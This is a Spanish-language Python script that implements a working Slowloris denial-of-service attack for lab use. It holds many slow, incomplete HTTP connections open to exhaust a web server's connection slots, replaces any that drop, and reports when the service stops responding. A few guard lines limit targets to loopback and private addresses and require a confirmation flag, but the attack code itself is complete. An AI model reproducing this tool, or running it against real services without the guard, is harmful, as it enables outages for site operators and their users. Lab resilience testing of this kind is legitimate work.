"""
slowloris_lab.py  -  Herramienta de prueba DoS (tipo Slowloris) PARA LABORATORIO.

QUE HACE
    Abre muchas conexiones TCP contra el servicio HTTP y las mantiene vivas
    enviando cabeceras HTTP INCOMPLETAS, muy lentamente. El servidor deja esas
    conexiones "a la espera" de que la peticion termine; cuando se ocupan todas
    las ranuras de conexion (connection_limit), los clientes legitimos ya no
    consiguen conectarse. Es un ataque de AGOTAMIENTO DE CONEXIONES: gasta muy
    poco ancho de banda y no envia una sola peticion completa.

ALCANCE Y SEGURIDAD (importante)
    - Solo permite atacar objetivos de LABORATORIO: direcciones de loopback
      (127.0.0.0/8, ::1) o redes privadas (10/8, 172.16/12, 192.168/16).
      Cualquier objetivo publico es RECHAZADO. Nunca lo uses fuera de tu
      laboratorio aislado ni contra sistemas de terceros.
    - Tiene un LIMITE DE DURACION: se detiene solo al cumplirse --duracion.
    - Se puede detener en cualquier momento con Ctrl + C (parada limpia).

USO
    python slowloris_lab.py                         # 127.0.0.1:5000, 150 conex, 60 s
    python slowloris_lab.py --host 127.0.0.1 --port 5000 --conexiones 200 --duracion 90 --si-acepto

PARAMETROS CLAVE
    --conexiones  numero de conexiones lentas a mantener abiertas.
    --intervalo   cada cuantos segundos se "gotea" una cabecera para no expirar.
    --duracion    tope de tiempo; al alcanzarlo, el ataque se detiene solo.
"""
import argparse
import ipaddress
import os
import random
import socket
import sys
import threading
import time
from urllib.parse import urlparse


def objetivo_por_defecto():
    """Lee el objetivo de la variable de entorno OBJETIVO o del archivo objetivo.py."""
    v = os.environ.get("OBJETIVO")
    if v:
        return v
    try:
        import objetivo
        return objetivo.OBJETIVO
    except Exception:
        return None

_lock = threading.Lock()
_estado = {"vivas": 0, "creadas": 0, "caidas": 0}


def es_objetivo_de_laboratorio(host):
    """Devuelve (ok, ip, motivo). Solo acepta loopback o redes privadas."""
    try:
        ip = socket.gethostbyname(host)
    except socket.gaierror as e:
        return False, None, f"no se pudo resolver el host ({e})"
    try:
        dir_ip = ipaddress.ip_address(ip)
    except ValueError:
        return False, ip, "direccion IP invalida"
    if dir_ip.is_loopback or dir_ip.is_private:
        return True, ip, "objetivo de laboratorio permitido"
    return False, ip, "objetivo NO permitido (solo loopback o redes privadas de laboratorio)"


def crear_socket_lento(host, port):
    """Abre una conexion y envia una peticion HTTP deliberadamente incompleta."""
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(4)
    s.connect((host, port))
    # Linea de peticion + cabecera inicial, SIN la linea en blanco final:
    # el servidor seguira esperando el resto de las cabeceras.
    s.send(f"GET /?{random.randint(0, 99999)} HTTP/1.1\r\n".encode())
    s.send(f"Host: {host}\r\n".encode())
    s.send(b"User-Agent: SlowlorisLab/1.0 (laboratorio-seguridad)\r\n")
    s.send(b"Accept-Language: es-ES,es;q=0.9\r\n")
    return s


def gotear(s):
    """Envia una cabecera basura para mantener viva la conexion (keep-alive)."""
    s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode())


def probar_servicio(host, port, timeout=3):
    """Comprueba si el servicio responde a un cliente normal. Devuelve (vivo, ms)."""
    t0 = time.perf_counter()
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(f"GET / HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode())
            data = s.recv(16)
            ms = (time.perf_counter() - t0) * 1000
            return (bool(data), ms)
    except OSError:
        return (False, (time.perf_counter() - t0) * 1000)


def main():
    p = argparse.ArgumentParser(description="Prueba DoS tipo Slowloris para laboratorio (solo loopback/privadas).")
    p.add_argument("--url", default=objetivo_por_defecto(),
                   help="URL del objetivo. Por defecto usa la variable OBJETIVO (entorno o dos/objetivo.py).")
    p.add_argument("--host", default="127.0.0.1", help="Host objetivo (por defecto 127.0.0.1).")
    p.add_argument("--port", type=int, default=5000, help="Puerto objetivo (por defecto 5000).")
    p.add_argument("--conexiones", type=int, default=150, help="Conexiones lentas a mantener (por defecto 150).")
    p.add_argument("--intervalo", type=int, default=5, help="Segundos entre comprobaciones del servicio (por defecto 5).")
    p.add_argument("--duracion", type=int, default=60, help="Duracion maxima en segundos (por defecto 60).")
    p.add_argument("--si-acepto", action="store_true",
                   help="Confirma que es tu propio servicio en un laboratorio aislado y autorizado.")
    args = p.parse_args()

    # Si se da una URL completa, se extraen host y puerto de ella.
    if args.url:
        u = urlparse(args.url if "//" in args.url else "http://" + args.url)
        if u.hostname:
            args.host = u.hostname
        args.port = u.port or (443 if u.scheme == "https" else 80)

    ok, ip, motivo = es_objetivo_de_laboratorio(args.host)
    print("=" * 60)
    print(" PRUEBA DoS (SLOWLORIS) - USO EXCLUSIVO DE LABORATORIO")
    print("=" * 60)
    print(f"  Objetivo   : {args.host}:{args.port}  ->  {ip}")
    print(f"  Validacion : {motivo}")
    if not ok:
        print("\n  [ABORTADO] El objetivo no es de laboratorio. No se ejecuta nada.")
        sys.exit(1)
    if not args.si_acepto:
        print("\n  Esta prueba solo debe usarse contra TU PROPIO servicio en un")
        print("  laboratorio aislado y con autorizacion. Vuelve a ejecutar con la")
        print("  bandera  --si-acepto  para confirmarlo.")
        sys.exit(2)

    print(f"  Conexiones : {args.conexiones}")
    print(f"  Intervalo  : {args.intervalo} s   |   Duracion max: {args.duracion} s")
    print("-" * 60)
    print("  Iniciando... (Ctrl + C para detener antes de tiempo)")
    print("=" * 60)

    sockets = []
    # Fase 1: abrir el maximo de conexiones posible.
    for i in range(args.conexiones):
        try:
            s = crear_socket_lento(args.host, args.port)
            sockets.append(s)
            with _lock:
                _estado["creadas"] += 1
        except socket.error:
            with _lock:
                _estado["caidas"] += 1
            # Si el servidor ya no acepta conexiones, dejamos de insistir.
            break

    inicio = time.time()
    hora_inicio = time.strftime("%H:%M:%S")
    print(f"[{hora_inicio}] Conexiones abiertas: {len(sockets)}")

    caido_antes = False
    try:
        # Fase 2: mantener vivas las conexiones y reponer las que se caigan.
        while time.time() - inicio < args.duracion:
            vivas = 0
            for s in list(sockets):
                try:
                    gotear(s)
                    vivas += 1
                except socket.error:
                    sockets.remove(s)
                    try:
                        s.close()
                    except socket.error:
                        pass
            # Intentar reabrir para mantener la presion.
            while len(sockets) < args.conexiones:
                try:
                    sockets.append(crear_socket_lento(args.host, args.port))
                except socket.error:
                    break
            with _lock:
                _estado["vivas"] = vivas
            # Sonda: comprobar si el servicio responde a un cliente normal.
            vivo, ms = probar_servicio(args.host, args.port)
            estado = f"RESPONDE ({ms:.0f} ms)" if vivo else ">>> SERVICIO CAIDO (no responde) <<<"
            transcurrido = int(time.time() - inicio)
            print(f"[{time.strftime('%H:%M:%S')}] +{transcurrido:>3}s  conexiones: {vivas:>4}  |  servicio: {estado}")
            # Aviso del momento exacto del cambio de estado.
            if (not vivo) and (not caido_antes):
                print(f"    *** El servicio DEJO DE RESPONDER a los {transcurrido} s del inicio del ataque. ***")
            if vivo and caido_antes:
                print(f"    *** El servicio VOLVIO a responder. ***")
            caido_antes = not vivo
            time.sleep(args.intervalo)
    except KeyboardInterrupt:
        print("\n[Ctrl+C] Deteniendo la prueba por peticion del operador...")
    finally:
        for s in sockets:
            try:
                s.close()
            except socket.error:
                pass
        hora_fin = time.strftime("%H:%M:%S")
        print("-" * 60)
        print(f"  Inicio: {hora_inicio}   Fin: {hora_fin}")
        print(f"  Conexiones cerradas. El servicio deberia recuperarse enseguida.")
        print("=" * 60)


if __name__ == "__main__":
    main()
